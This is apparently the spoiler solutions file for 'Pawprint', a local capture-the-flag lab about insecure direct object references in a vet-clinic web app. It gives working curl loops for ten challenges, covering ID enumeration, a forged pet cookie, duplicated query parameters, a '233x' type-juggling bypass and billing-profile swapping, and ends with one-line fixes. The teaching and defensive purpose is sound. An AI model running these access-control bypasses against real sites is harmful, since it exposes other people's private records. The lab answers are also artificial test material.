# Solutions · Insecure direct object references (Pawprint)

Spoilers. Flags are random for every new container, so this file shows where each one lives and
how to reach it. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8170`

The commands need a client's session. This registers a new client and keeps the cookie (or
register in the browser, and put the value of your `pp_session` cookie in `S` and your username
in `ME`). The numbers below are the ones a first account gets (client 27, pet 30, invoice 1043,
certificate 0165, result 59, prescription 5041, visit 261, billing profile 327); yours are on
your own pages.

```bash
B=http://127.0.0.1:8170
ME=player$RANDOM
S=$(curl -s -o /dev/null -c - $B/account/register -d "name=Player&username=$ME&password=Sunday-2026x&pet=Biscuit&species=Dog" | awk '$6=="pp_session"{print $7}')
X=(-b "pp_session=$S")
```

| # | Challenge | Bug | Where the flag is |
|---|-----------|-----|-------------------|
| 1 | Somebody else's invoice | `/invoices/N` never checks the owner | note of invoice 1017 (Odalys Brandt) |
| 2 | Travel papers | `/certificates/NUMBER.txt` serves any certificate | remarks of certificate 0093 (Ravioli) |
| 3 | A private reference | the reference is `md5(N)` | summary of result 37 (Dumpling) |
| 4 | Today's care plan | the pet is read from the `pp_pet` cookie | care plan of pet 15 (Admiral) |
| 5 | For the pharmacy | the print view has no check | pharmacy note of prescription 5023 |
| 6 | The kennel door | anyone can add a sitter to any pet | handling notes of pet 12 (Noodle) |
| 7 | Past the gateway | the gateway reads the first `client`, the service the last | memo of client 14 (Henrietta Solberg) |
| 8 | Visit notes | owner looked up by text, visit fetched by number | notes of visit 233 |
| 9 | Pet of the month | the card identifier leaks in `/api/v2/spotlight` | pickup code on Philippa's card |
| 10 | Bill to | `/billing/use` stores any profile, the invoice print view shows it | purchase order of profile 319 (the shelter) |

---

## 1 · Somebody else's invoice

Your invoice is the newest one: `/invoices/1043` for the first account made since the lab started. The others are below it.

```bash
for n in $(seq 1001 1042); do curl -s "${X[@]}" "$B/invoices/$n" | grep -o 'FLAG{[^}]*}'; done
```

## 2 · Travel papers

Your certificate downloads from `/certificates/PP-2026-0165.txt`: prefix, year, a counter of
four digits.

```bash
for n in $(seq -w 1 164); do curl -s "${X[@]}" "$B/certificates/PP-2026-0$n.txt" | grep -o 'FLAG{[^}]*}'; done
```

## 3 · A private reference

The page of your result says "Lab result no. 59" and its address ends in
`ref=093f65e080a295f8076b1c5722a46aa2`, which is `printf %s 59 | openssl md5 -r`.

```bash
for n in $(seq 1 58); do
  curl -s "${X[@]}" "$B/results/view?ref=$(printf %s $n | openssl md5 -r | cut -d' ' -f1)" | grep -o 'FLAG{[^}]*}'
done
```

## 4 · Today's care plan

`POST /home/pet` with somebody else's pet is refused. The choice is kept in the `pp_pet`
cookie: `eyJwZXQiOjMwfQ==` is `{"pet":30}`. The dashboard trusts it.

```bash
for n in $(seq 1 29); do
  curl -s -b "pp_session=$S; pp_pet=$(printf '{"pet":%d}' $n | base64)" "$B/home" | grep -o 'FLAG{[^}]*}'
done
```

## 5 · For the pharmacy

`/prescriptions/N` answers 403 for a prescription of somebody else and 404 for a number that
does not exist. The print view of the same prescription does not check anything.

```bash
for n in $(seq 5001 5040); do curl -s "${X[@]}" "$B/prescriptions/$n/print" | grep -o 'FLAG{[^}]*}'; done
```

## 6 · The kennel door

The form on your own pet's page posts a username to `/pets/30/sitters`. The address takes any
pet number and never asks whose pet it is. Make yourself a sitter, then open the file, which
sitters are allowed to do.

```bash
for n in $(seq 1 29); do
  curl -s "${X[@]}" "$B/pets/$n/sitters" -d "username=$ME" -o /dev/null
  curl -s "${X[@]}" "$B/pets/$n" | grep -o 'FLAG{[^}]*}'
done
```

## 7 · Past the gateway

`/api/v2/statement?client=14` is refused by the gateway. The gateway reads the query string
itself and stops at the first `client`. The service behind it uses PHP's `$_GET`, which keeps
the last one. Your own client number goes first, the other client's last:

```bash
MINE=$(curl -s "${X[@]}" "$B/api/v2/me" | grep -o '"client": *[0-9]*' | grep -o '[0-9]*$')
for n in $(seq 1 26); do curl -s "${X[@]}" "$B/api/v2/statement?client=$MINE&client=$n" | grep -o 'FLAG{[^}]*}'; done
```

## 8 · Visit notes

`/api/v2/visits/233`, `0233`, `%2b233` and `233.0` are all refused: the database still
recognises them as visit 233 when it looks for the owner. `233x` is not a number for the
database, so no owner is found and the check is skipped. The notes are then fetched with
`(int) "233x"`, which is 233.

```bash
for n in $(seq 201 260); do curl -s "${X[@]}" "$B/api/v2/visits/${n}x" | grep -o 'FLAG{[^}]*}'; done
```

## 9 · Pet of the month

Cards are version 4 UUIDs, and the card API answers anyone who is signed in. The front page
loads the pet of the month from a public endpoint whose JSON includes the owner's card.

```bash
CARD=$(curl -s "$B/api/v2/spotlight" | grep -o '[0-9a-f-]\{36\}')
curl -s "${X[@]}" "$B/api/v2/cards/$CARD"
```

## 10 · Bill to

`/billing/profiles/N` answers 403 for the profiles that exist (301 to 326) and 404 for the
rest, and never shows one that is not yours. `POST /billing/use` stores any existing profile
number in your account. The billing page shows nothing new, but the print view of your own
invoice is made out to whatever profile your account points at. `INVOICE` is your newest
invoice and `PROFILE` your own billing profile, which the last line puts back.

```bash
INVOICE=$(curl -s "${X[@]}" "$B/invoices" | grep -o 'href="/invoices/[0-9]*"' | grep -o '[0-9]*' | sort -n | tail -1)
PROFILE=$(curl -s "${X[@]}" "$B/api/v2/me" | grep -o '"billing_profile": *[0-9]*' | grep -o '[0-9]*$')
for n in $(seq 301 326); do
  curl -s "${X[@]}" "$B/billing/use" -d "profile_id=$n" -o /dev/null
  curl -s "${X[@]}" "$B/invoices/$INVOICE/print" | grep -oE 'Harbour Lane Dog Shelter|FLAG\{[^}]*\}'
done
curl -s "${X[@]}" "$B/billing/use" -d "profile_id=$PROFILE" -o /dev/null
```

---

## The fix, in one line each

1 to 3, 5: add `AND client_id = ?` to the query, with the client of the session. 4: keep the
choice in the session, or check it again when it is read. 6 and 10: check the owner of the
record on the action that writes, not on the page that shows the form. 7: one program, one
parser, one value. 8: convert to a number first, then use the same value for both questions,
and refuse when no owner is found. 9: a random identifier is not a permission.
